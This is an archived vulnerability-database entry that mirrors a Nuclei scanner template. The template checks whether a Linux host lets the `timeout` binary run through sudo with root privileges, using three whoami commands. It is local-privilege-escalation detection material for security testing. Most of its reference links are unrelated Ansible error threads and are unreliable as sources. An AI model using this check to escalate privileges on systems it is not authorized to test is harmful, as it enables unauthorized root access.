---
title: 'privesc-timeout: Timeout - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: privesc-timeout
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-timeout.yaml
biupoc_url: https://poc.biu.life/ti/TbRNP3ClkkUyRJkLpbgbil8njftqdVgHw5X15cUB584tWwpP4WmSlEByha87VWOgksUPflYkJc5K0BKax729rNU
references:
- https://oneuptime.com/blog/post/2026-02-21-fix-ansible-privilege-escalation-timeout/view
- https://stackoverflow.com/questions/57629369/timeout-waiting-for-privilege-escalation-prompt
- https://forum.ansible.com/t/timeout-xxs-waiting-for-privilege-escalation-prompt/40154
- https://github.com/ansible/ansible/issues/84483
- https://github.com/ansible/ansible/issues/84503
- https://discourse.roots.io/t/second-provision-fails-timeout-12s-waiting-for-privilege-escalation-prompt/21189
- https://dan.langille.org/2017/01/17/ansible-timeout-waiting-for-privilege-escalation-prompt/
- https://bobcares.com/blog/ansible-privilege-escalation-timeout/
- https://devops.stackexchange.com/questions/8935/waiting-for-privilege-escalation-prompt
- https://forum.ansible.com/t/msg-timeout-12s-waiting-for-privilege-escalation-prompt/10432
---

# privesc-timeout: Timeout - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TbRNP3ClkkUyRJkLpbgbil8njftqdVgHw5X15cUB584tWwpP4WmSlEByha87VWOgksUPflYkJc5K0BKax729rNU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：privesc-timeout
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The timeout command is used to run a command with a specified time limit. It is commonly used to prevent a command from running indefinitely and to enforce a time restriction on its execution.

## PoC

```yaml
id: privesc-timeout

info:
  name: Timeout - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The timeout command is used to run a command with a specified time limit. It is commonly used to prevent a command from running indefinitely and to enforce a time restriction on its execution.
  reference:
    - https://gtfobins.github.io/gtfobins/timeout/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,timeout,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      timeout 7d whoami

  - engine:
      - sh
      - bash
    source: |
      sudo timeout 7d whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100c042743d058a22bfcb91fdd4b81699d0cbf639618c1c41eba3018ecaac009311022100c1a34333b4042ff424645190eeb4c5c29c76ae7332731b2cc8a8cbea2128e587:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-timeout-timeout-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-timeout-timeout-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-timeout.yaml
- https://oneuptime.com/blog/post/2026-02-21-fix-ansible-privilege-escalation-timeout/view
- https://stackoverflow.com/questions/57629369/timeout-waiting-for-privilege-escalation-prompt
- https://forum.ansible.com/t/timeout-xxs-waiting-for-privilege-escalation-prompt/40154
- https://github.com/ansible/ansible/issues/84483
- https://github.com/ansible/ansible/issues/84503
- https://discourse.roots.io/t/second-provision-fails-timeout-12s-waiting-for-privilege-escalation-prompt/21189
- https://dan.langille.org/2017/01/17/ansible-timeout-waiting-for-privilege-escalation-prompt/
- https://bobcares.com/blog/ansible-privilege-escalation-timeout/
- https://devops.stackexchange.com/questions/8935/waiting-for-privilege-escalation-prompt
- https://forum.ansible.com/t/msg-timeout-12s-waiting-for-privilege-escalation-prompt/10432
